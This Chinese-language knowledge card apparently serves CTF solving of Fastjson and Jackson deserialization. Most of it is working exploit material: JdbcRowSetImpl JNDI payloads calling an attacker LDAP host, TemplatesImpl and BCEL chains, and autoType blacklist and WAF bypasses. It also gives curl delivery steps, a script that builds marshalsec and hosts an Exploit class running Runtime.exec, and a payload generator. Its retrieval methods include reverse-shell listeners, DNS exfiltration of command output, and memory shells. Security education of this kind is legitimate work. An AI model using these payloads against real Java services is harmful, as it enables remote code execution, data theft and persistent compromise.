---
title: Fastjson 与 Jackson 反序列化
categories: ["web"]
topics: ["fastjson autoType", "JNDI 注入链", "Jackson 多态", "gadget 构造"]
signals: ["@type", "autoType", "JdbcRowSetImpl", "enableDefaultTyping", "expectClass"]
load_when: 后端把 JSON 请求体反序列化成对象、响应或报错里出现 @type/类名、或题目提示 fastjson/jackson 依赖时加载
---

# Fastjson 与 Jackson 反序列化

> **适用版本**：fastjson 1.2.x（1.2.24 及更早默认放行 autoType，1.2.25 之后进入黑名单/白名单时代，各小版本行为差异极大，一律以实测为准）；fastjson2 2.x；jackson-databind 2.x
> **最后更新**：2026-12-05
> **覆盖**：`@type` 语义与 autoType 三态、`JdbcRowSetImpl`→JNDI 出网链、`TemplatesImpl`/BCEL/xbean 本地链、`expectClass` 与 safeMode、Jackson `enableDefaultTyping` 与 gadget 落地
> **参考**：alibaba/fastjson、alibaba/fastjson2、FasterXML/jackson-databind wiki、mbechler/marshalsec、frohoff/ysoserial

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：请求体是 JSON，且后端在收参时做「多态反序列化」——即会根据 JSON 里的类型名去 `TypeUtils.loadClass` 再反射 `newInstance`。fastjson 用 `@type` 做这件事；Jackson 用 `["类名", {...}]` 的数组式包装、`@class` 属性或 `enableDefaultTyping`。

第二信号是**报错回显**：提交一个不存在的类名，若响应出现 `autoType is not support`、`com.alibaba.fastjson.JSONException`、`ClassNotFoundException`、`IllegalArgumentException: com.xxx`，基本可断定是 fastjson；出现 `Invalid type definition for the root-level object`、`Unexpected token (VALUE_STRING), expected START_ARRAY` 则更像 Jackson。

第三信号是**依赖**：`pom.xml`/`build.gradle`/`lib/*.jar` 里出现 fastjson 或 jackson-databind，同时存在一个「吃 JSON 的功能点」（导入、回调、RPC、缓存、配置下发）。

```bash
# 1) 找依赖与版本（拿到源码或 jar 时）
grep -rn "fastjson\|jackson-databind" pom.xml build.gradle* 2>/dev/null
unzip -l app.jar | grep -iE "fastjson|jackson-databind"

# 2) 指纹探测：给必然失败的类名，看报错是否泄露栈
curl -s -X POST http://target/api/parse -H 'Content-Type: application/json' \
  -d '{"@type":"aaa.bbb.ccc","x":1}' | head -c 500

# 3) 探测能否出网（不出网就别走 JNDI 链，改本地 gadget）
curl -s -X POST http://target/api/parse -H 'Content-Type: application/json' \
  -d '{"@type":"java.net.Inet4Address","val":"probe.example-dnslog.com"}'

# 4) 探测 expectClass/safeMode 行为（错误信息会暴露期望类型）
curl -s -X POST http://target/api/parse -H 'Content-Type: application/json' \
  -d '{"@type":"java.lang.Class","val":"aaa.bbb"}' | head -c 300
```

| 现象 | 推断 |
| --- | --- |
| 报错含 `autoType is not support` | fastjson 1.2.25+，全局 autoType 关闭且类不在白名单 |
| 报错含 `safeMode not support autoType` | 1.2.68+ 开了 safeMode，`@type` 面直接死掉 |
| 报错含 `Invalid type definition for the root-level object` | Jackson 的 default typing 已开启 |
| `{"@type":"java.lang.AutoCloseable"}` 返回 200/空 body | 存在 autoType 面候选，需继续用具体接口类验证 |
| 全 500 且无栈、也无 DNS 回连 | 异常被全局捕获 + 不出网，改盲打延时/回显链 |
| 回显 `expectClass` 相关栈帧 | 走 expectClass 分支的白名单绕过思路 |

## 核心知识点

### @type 的语义：谁决定 new 哪个类

fastjson 解析对象时，若首个 key 是 `@type`，其字符串值会交给 `TypeUtils.loadClass(name, defaultClassLoader)`，加载成功后 `newInstance`，再用 JSON 里其余字段调用 setter 填充。**类型名完全由外部输入控制**，这就是所有问题的根。

```json
{"@type":"com.example.Foo","name":"a","age":1}
```

对应 `JSON.parseObject(body)`、`JSON.parseObject(body, Object.class)`、`JSON.parse(body)` 三类入口。注意区分：

- `parseObject(body, Object.class)`：不带具体期望类型，通常**不**放行 autoType。
- `parseObject(body, Foo.class)`：带 expectClass。1.2.68+ 里，`@type` 指向的类必须与 `Foo` 的期望类型匹配，这是当年「绕过与反绕过」的主战场。
- `parseObject(body, Feature.SupportAutoType)`：显式打开 autoType，等价于开发把门开着。

### autoType 的三个状态

| 状态 | 触发方式 | `@type` 行为 |
| --- | --- | --- |
| 放行 | 1.2.24 及更早默认；或 `ParserConfig.getGlobalInstance().setAutoTypeSupport(true)`；或 `Feature.SupportAutoType` | 任意可加载类都 new |
| 黑名单 | 1.2.25+ 默认 | 命中黑名单拒绝，其余放行（这就是各版本绕过存在的空间） |
| 白名单 + safeMode | 1.2.68+ 开 `-Dfastjson.parser.safeMode=true` | 一律拒绝，只能靠 `@type` 之外的 sink |

判断当前处于哪一态，最省事的办法是打一个「必然存在但确定在黑名单里」的类名，观察错误文案：文案是 `autoType is not support` 说明在白名单/黑名单态，文案是 `safeMode not support autoType` 说明 safeMode 已开。

### JdbcRowSetImpl：最经典的 JNDI 出网链

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/Exploit","autoCommit":true}
```

原理链条：`setAutoCommit(true)` → `connect()` → `InitialContext().lookup(this.dataSourceName)`。也就是说整条链只需要一个「setter 里做 JNDI lookup」的原生类，不需要任何第三方 gadget。

- JDK 版本决定后续能不能落地：JDK 8u191/7u201/6u211 之后，LDAP 的 `javaCodeBase` 远程加载被 `com.sun.jndi.ldap.object.trustURLCodebase=false` 默认关闭，此时 `ldap://` 只能走「返回 Reference 指向本地已有工厂类」或「返回序列化数据（`javaSerializedData`）配合本机 gadget」两种方式。
- 字段名匹配：fastjson 会做 `setDataSourceName` 的驼峰推断，`dataSourceName`/`datasourcename` 通常都能命中（大小写不敏感，需实测目标写法）。
- 失败分支：报 `autoType is not support` → 该类不在白名单，改走 expectClass 分支或换 `java.lang.Exception` 之类可加载的超类做跳板；`dataSourceName` 类型报错 → 检查是否被 `@JSONField` 改名；无回连 → 目标出网受限，改 DNS 验证再换本地链。

### 不出网备选：TemplatesImpl / BCEL / xbean

`TemplatesImpl`（JDK 自带，`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`）是「无出网、无第三方依赖」的首选，但需要能赋值私有字段：

```json
{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl",
 "_bytecodes":["yv66vgAAADQ..."],
 "_name":"a","_tfactory":{},"_outputProperties":{}}
```

前提是解析入口带了 `Feature.SupportNonPublicField`（很多真实业务确实开了，用于反序列化私有字段的 DTO）。`_bytecodes` 里放继承 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet` 的类字节码，`newTransformer()` 时触发其静态块。

BCEL 链（Tomcat 环境常见）：

```json
{"@type":"org.apache.tomcat.dbcp.dbcp2.BasicDataSource",
 "driverClassLoader":{"@type":"com.sun.org.apache.bcel.internal.util.ClassLoader"},
 "driverClassName":"$$BCEL$$$l$8b$I$A$A$A$A$A$A$A..."}
```

`$$BCEL$$` 开头的串由 `ClassLoader` 解码后 `defineClass`，属于「不落盘、不依赖 URLClassLoader」的本地执行。Tomcat 里包名可能是 `org.apache.tomcat.dbcp.dbcp2`（Tomcat 8.5+/9）或 `org.apache.commons.dbcp2`（外置依赖），需按实际 jar 选。

xbean-reflect 链（1.2.62 前后被大量讨论的绕过）：

```json
{"@type":"org.apache.xbean.propertyeditor.JndiConverter","asText":"ldap://attacker:1389/Exploit"}
```

它的价值在于「即使 JDK 打了 trustURLCodebase 补丁也能用于二次跳转」，但强依赖目标 classpath 里有 xbean。同类还有 `javax.management.BadAttributeValueExpException`、`org.apache.ibatis.datasource.jndi.JndiDataSourceFactory` 等，是否存在于目标需实测。

### expectClass 与 safeMode：1.2.68+ 的行为

带 expectClass 的解析入口形如 `JSON.parseObject(body, SomeInterface.class)`，fastjson 会把 `SomeInterface` 记进期望类型映射，之后 `@type` 只要是它的实现类就**不再走黑名单校验**。社区最常引用的「万能接口」是 `java.lang.AutoCloseable`：

```json
{"@type":"java.lang.AutoCloseable",
 "@type":"com.sun.rowset.JdbcRowSetImpl",
 "dataSourceName":"ldap://attacker:1389/Exploit","autoCommit":true}
```

第一层 `@type` 把期望类型对齐，第二层才是真正的 gadget 类。这套写法在不同 1.2.6x 小版本上的成功率差别很大（部分版本序列化/反序列化会丢弃重复 key），务必实测。

safeMode 是釜底抽薪：`-Dfastjson.parser.safeMode=true` 后所有 autoType 拒绝，`@type` 面彻底无效，只能转去 Jackson 侧、或找别的入口（如 `JSON.parse` 之外的 `@JSONField(deserializeUsing=...)` 自定义反序列化器、JNDI 参数直接注入）。

### Jackson 多态：enableDefaultTyping 与 @class

Jackson 侧需要开发显式打开多态：

```java
ObjectMapper om = new ObjectMapper();
om.enableDefaultTyping();                                   // 2.9 及以前
om.activateDefaultTyping(LaissezFaireSubTypeValidator.instance,
        ObjectMapper.DefaultTyping.NON_FINAL);              // 2.10+
```

开启后，JSON 里出现**数组式类型包装**：

```json
["com.example.Foo", {"name":"a","age":1}]
```

或字段级 `@JsonTypeInfo(use = Id.CLASS)` 时出现 `@class`：

```json
{"@class":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/Exploit","autoCommit":true}
```

与 fastjson 的关键差异：Jackson 只负责「实例化 + 调 setter/getter」，**没有内置的 `loadClass` 白名单之外的黑名单**（2.10 之前只有 `SubTypeValidator` 的手写黑名单），因此只要目标类有「setter 里干坏事」或「getter 里干坏事」就能用；同时 Jackson 要求字段可见性/注解匹配，`_bytecodes` 这类私有字段基本写不进去，这也是 Jackson 侧更偏好 JNDI 型 setter 的原因。

### 版本与黑名单绕过的时间线（以实测为准）

- **1.2.24 及以前**：autoType 默认放行，`JdbcRowSetImpl` 直接打。
- **1.2.25–1.2.41**：引入黑名单；`TypeUtils.loadClass` 会剥掉首个 `L` 或 `[`，于是 `Lcom.sun.rowset.JdbcRowSetImpl;` 这种写法绕过。
- **1.2.42**：黑名单改存 hash，双写 `LL` 被修；随后 `[` 前缀绕过被广泛使用（需实测是否仍有效）。
- **1.2.47**：用 `{"@type":"java.lang.Class","val":"目标类"}` 先把目标塞进 `mappings` 缓存，后续引用直接命中缓存跳过检查。
- **1.2.62 / 1.2.66 附近**：xbean `JndiConverter`、`java.lang.AutoCloseable` 跳板等相继被填。
- **1.2.68**：引入 safeMode 与 expectClass 对齐逻辑。
- **1.2.80 及以后**：需要 `autoTypeSupport=true` 且配合特定第三方 gadget（groovy、c3p0、hikari、tomcat 内部类等），不再有「通用原生链」。

具体哪个版本还能用哪条链，取决于目标 classpath 与开关，**不要照抄版本号下结论，一定实测**。

## 攻击链与解题流程

### Step 1 — 定位反序列化入口

**目的**：确认哪个接口/字段真正进了 `parseObject`，而不是被 Spring 的 `@RequestBody` 当成普通 DTO（后者同样可能是 fastjson 消息转换器）。

**命令**：

```bash
# 逐个可疑接口打「必然失败的类名」，比对返回体差异
for u in /api/parse /api/import /api/callback /api/config; do
  echo "== $u"; curl -s -m 5 -X POST "http://target$u" \
    -H 'Content-Type: application/json' -d '{"@type":"aaa.bbb"}'; echo
done
```

**前提**：知道至少一个吃 JSON 的接口。

**失败分支**：所有接口都返回统一错误页 → 说明异常被全局处理，转 Step 2 用盲打（DNS/延时）判断，而不要指望报错。

### Step 2 — 判定 autoType 状态与出网能力

**目的**：在选链之前先确定「能不能 `@type`」「能不能出网」两个变量。

**命令**：

```bash
# A. autoType 是否放行（用无副作用的类）
curl -s -X POST http://target/api/parse -H 'Content-Type: application/json' \
  -d '{"@type":"java.lang.AutoCloseable"}'
# B. 出网探测，一次 DNS 请求即可
curl -s -X POST http://target/api/parse -H 'Content-Type: application/json' \
  -d '{"@type":"java.net.Inet4Address","val":"probe.xxxx.dnslog.cn"}'
```

**前提**：有可控的 DNSLog 平台（ceye/dnslog 均可）。

**失败分支**：A 报 `autoType is not support` → 走 expectClass/白名单；B 无任何回连 → 目标不出网，直接跳到 `TemplatesImpl`/BCEL 本地链，别浪费时间搭 LDAP。

### Step 3 — 选链：出网 JNDI / 本地 TemplatesImpl / 第三方 gadget

**目的**：按 Step 2 的结论三选一，避免「明明不出网还在调 LDAP」。

**命令**：

```bash
# 出网：起 LDAP + HTTP codebase
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer \
  "http://attacker:8000/#Exploit" 1389
python3 -m http.server 8000     # 放 Exploit.class

# 不出网：TemplatesImpl，用 javac 编译恶意 translet 后取 base64
javac -source 8 -target 8 Exploit.java
base64 -w0 Exploit.class
```

**前提**：`marshalsec` 需要 JDK 8；TemplatesImpl 需要入口带 `SupportNonPublicField`。

**失败分支**：LDAP 收到回连但目标没执行 → JDK 高版本 trustURLCodebase 关闭，改「LDAP 返回本地工厂 Reference」或「LDAP 返回 `javaSerializedData` + 目标机器上已有的 gadget」。

### Step 4 — 构造并投递 payload

**目的**：把链包成业务接口真正接受的结构（很多时候要套一层 `{"data": "<json string>"}` 或 form 字段里塞 JSON）。

**命令**：

```bash
# 直接 JSON
curl -s -X POST http://target/api/parse -H 'Content-Type: application/json' \
  -d '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/Exploit","autoCommit":true}'

# 双层（外层是普通 DTO，内层字符串再被 fastjson 解析）
curl -s -X POST http://target/api/parse -H 'Content-Type: application/json' \
  -d '{"data":"{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://attacker:1389/Exploit\",\"autoCommit\":true}"}'

# form 里塞 JSON
curl -s -X POST http://target/api/form -d 'payload={"@type":"..."}'
```

**前提**：Step 3 的链在目标上可落地（类存在、开关匹配）。

**失败分支**：报 JSON 语法错误 → 检查嵌套层的转义；报字段不存在 → 用 `@JSONField` 别名或改驼峰写法；一次成功一次失败 → 检查是否被缓存/限流。

### Step 5 — 验证与取结果

**目的**：确认代码真的执行了，并把 flag 拿回来（回显 / 反连 / 内存马）。

**命令**：

```bash
# 反连验证
nc -lvnp 4444
# 回显：命令输出塞进 DNS 子域
curl -s -X POST http://target/api/parse -H 'Content-Type: application/json' \
  -d '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/echo","autoCommit":true}'
```

**前提**：容器内可执行命令、有回显通道。

**失败分支**：只有 DNS 回连没有命令输出 → 用 DNS 外带（`nslookup $(id).xxx.dnslog.cn`）；完全无回显 → 上内存马（Filter/Servlet）再由 HTTP 触发。

## 常见变体与绕过

- **`@type` 被 WAF 拦**：JSON 支持 Unicode 转义，`\u0040type` 与 `@type` 等价；也可利用 fastjson 对 key 大小写不敏感的特性换写法（需实测）。
- **`LL`／`[`／`L...;` 前缀**：`TypeUtils.loadClass` 的历史实现会剥首字符，老版本上 `[com.sun.rowset.JdbcRowSetImpl` 之类写法可绕过黑名单。
- **`java.lang.Class` 缓存预热**：`{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}` 先加载，再引用目标类时走缓存跳过检查（1.2.47 前后）。
- **expectClass 对齐**：入口是 `parseObject(body, XxxInterface.class)` 时，用实现类/`java.lang.AutoCloseable` 做第一层 `@type`。
- **嵌套与二次解析**：入口只做 `JSON.parseObject(body)` 拿 `String`，再由业务代码二次 `parseObject`——这时要在内层字符串上下手。
- **Jackson 数组式包装**：`["com.sun.rowset.JdbcRowSetImpl", {...}]`，或带 `@class`；如果只开了 `NON_FINAL` typing，注意被包装对象的声明类型必须非 final。
- **Jackson 黑名单绕过**：2.9+ 的 `SubTypeValidator` 只黑名单了若干知名类，找「未列入但 setter 有毒」的类（数据源、模板引擎、日志框架初始化类）更实际。
- **fastjson2 差异**：fastjson2 的 autoType 默认更严格（`JSONReader.Feature.SupportAutoType` 需显式开启），老 payload 常直接失效，别把 1.x 经验硬套。
- **绕过「不出网」**：`TemplatesImpl` + `SupportNonPublicField`、BCEL `$$BCEL$$`、`javax.imageio`/`xbean` 类链、JNDI 本地工厂（Tomcat `BeanFactory` + EL）。
- **绕过「无回显」**：DNS 外带、写文件到 web 目录、内存马、`JdbcRowSetImpl` 打到自己搭的恶意 LDAP 拿 `javaSerializedData` 做二次反序列化。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本/说明 | 用途 |
| --- | --- | --- |
| JDK | 8（最好 8u191 之前用于验证远程 codebase） | 起 LDAP/编译 payload |
| marshalsec | 0.0.3 左右 | `LDAPRefServer` / `RMIRefServer` |
| ysoserial | 最新 | 生成 `CommonsBeanutils1`/`URLDNS` 等序列化数据 |
| JNDIExploit / rogue-jndi | 需自备 | 免写代码的 LDAP 回连服务，含本地工厂与 Bypass 模块 |
| fastjson | 1.2.24 / 1.2.47 / 1.2.68 / 1.2.83（对照实验） | 本地复现不同绕过 |
| jackson-databind | 2.9.x / 2.10+ | 对照 `SubTypeValidator` 差异 |

### 模板 A：一键生成并投递 JNDI 链

```bash
# 1) 编译并启动恶意 LDAP
git clone https://github.com/mbechler/marshalsec && cd marshalsec
mvn -q clean package -DskipTests
java -cp target/marshalsec-0.0.3-SNAPSHOT-all.jar \
  marshalsec.jndi.LDAPRefServer "http://127.0.0.1:8000/#Exploit" 1389 &

# 2) 编译 payload 类并托管
mkdir -p www && cd www
cat > Exploit.java <<'EOF'
public class Exploit {
  static { try { Runtime.getRuntime().exec("touch /tmp/pwned"); } catch (Exception e) {} }
}
EOF
javac -source 8 -target 8 Exploit.java && cd ..
python3 -m http.server 8000 --directory www &

# 3) 投递
curl -s -X POST "$TARGET/api/parse" -H 'Content-Type: application/json' \
  -d "{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://$LHOST:1389/Exploit\",\"autoCommit\":true}"
```

### 模板 B：TemplatesImpl 无出网链生成

```python
# gen_templates.py —— 读取 Exploit.class，产出 TemplatesImpl payload
import base64, json, sys
bc = base64.b64encode(open(sys.argv[1], "rb").read()).decode()
payload = {
    "@type": "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl",
    "_bytecodes": [bc],
    "_name": "a",
    "_tfactory": {},
    "_outputProperties": {},
}
print(json.dumps(payload, ensure_ascii=False))
```

用法：`python3 gen_templates.py Exploit.class > p.json && curl -s -X POST "$TARGET/api/parse" -H 'Content-Type: application/json' --data-binary @p.json`。前提是目标入口开了 `Feature.SupportNonPublicField`，否则 `_bytecodes` 会被丢弃。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把「报错回显类名」当成「autoType 已开」 | 报错里看到 `ClassNotFoundException: com.sun.rowset.JdbcRowSetImpl` 就以为可用 | 该类在 JDK8 自带，报 not found 说明 classloader 视角不同，换 `java.lang.AutoCloseable` 再试 |
| 忘记 `SupportNonPublicField` | `TemplatesImpl` 返回 200 但无执行 | 报错里找 `_bytecodes` 被忽略的迹象；本地用同一个 fastjson 版本跑一遍对照 |
| 目标 JDK 已打 trustURLCodebase 补丁仍强打远程 codebase | LDAP 回连成功但无命令执行 | 换 `javaSerializedData` 或本地工厂 Reference；先在本地 JDK 8u191+ 复现确认限制 |
| 用错 jackson 包装格式 | `Unexpected token (VALUE_STRING), expected START_ARRAY` | 说明开了 default typing 但写成了对象而非数组，改 `["类名", {...}]` |
| 只测了一个接口就下结论 | 别的接口可能是 jackson 而非 fastjson | 对每个 JSON 入口分别打 `@type` 与数组式包装，比对报错 |
| 忽略内层二次解析 | 外层 DTO 正常 200，但 payload 是字符串 | 把 payload 序列化成字符串塞进任意 String 字段再观察 |

## 进阶方向

- **fastjson2 的多态面**：`JSONReader.Feature.SupportAutoType`、`JSONWriter.Feature.WriteClassName`，以及 fastjson2 是否在特定配置下仍会读 `@type`。
- **Jackson 2.10+ 的 `PolymorphicTypeValidator` 绕路**：自定义 validator 白名单过宽（如按包名前缀放行）时的逃逸；`C3P0`/`HikariCP`/`log4j` 的 setter 型 gadget。
- **无依赖 gadget 挖掘**：仅靠 JDK 自带类完成「读文件/写文件/执行」，例如 `javax.management`、`java.beans.EventHandler`、`TemplatesImpl` 的变体。
- **内存马与持久化**：通过反序列化注入 Filter/Servlet/Listener，绕开「一次性 RCE 拿不到 flag」的场景。
- **WAF 对抗**：JSON 层 Unicode/大小写/重复 key/深层嵌套绕关键字，配合分块传输绕过 body 检测。

## 参考来源

1. alibaba/fastjson — https://github.com/alibaba/fastjson（访问于 2026-12-05）
2. alibaba/fastjson2 — https://github.com/alibaba/fastjson2（访问于 2026-12-05）
3. FasterXML/jackson-databind — https://github.com/FasterXML/jackson-databind（访问于 2026-12-05）
4. jackson-databind Polymorphic Deserialization wiki — https://github.com/FasterXML/jackson-databind/wiki/Jackson-Polymorphic-Deserialization（访问于 2026-12-05）
5. mbechler/marshalsec — https://github.com/mbechler/marshalsec（访问于 2026-12-05）
6. frohoff/ysoserial — https://github.com/frohoff/ysoserial（访问于 2026-12-05）
7. Marshalling Pickles（Jackson/fastjson 反序列化面早期总结）— https://frohoff.github.io/appseccali-marshalling-pickles/（访问于 2026-12-05）
8. Oracle JNDI 远程加载限制说明（trustURLCodebase）— https://docs.oracle.com/javase/8/docs/technotes/guides/jndi/jndi-ldap.html（访问于 2026-12-05）
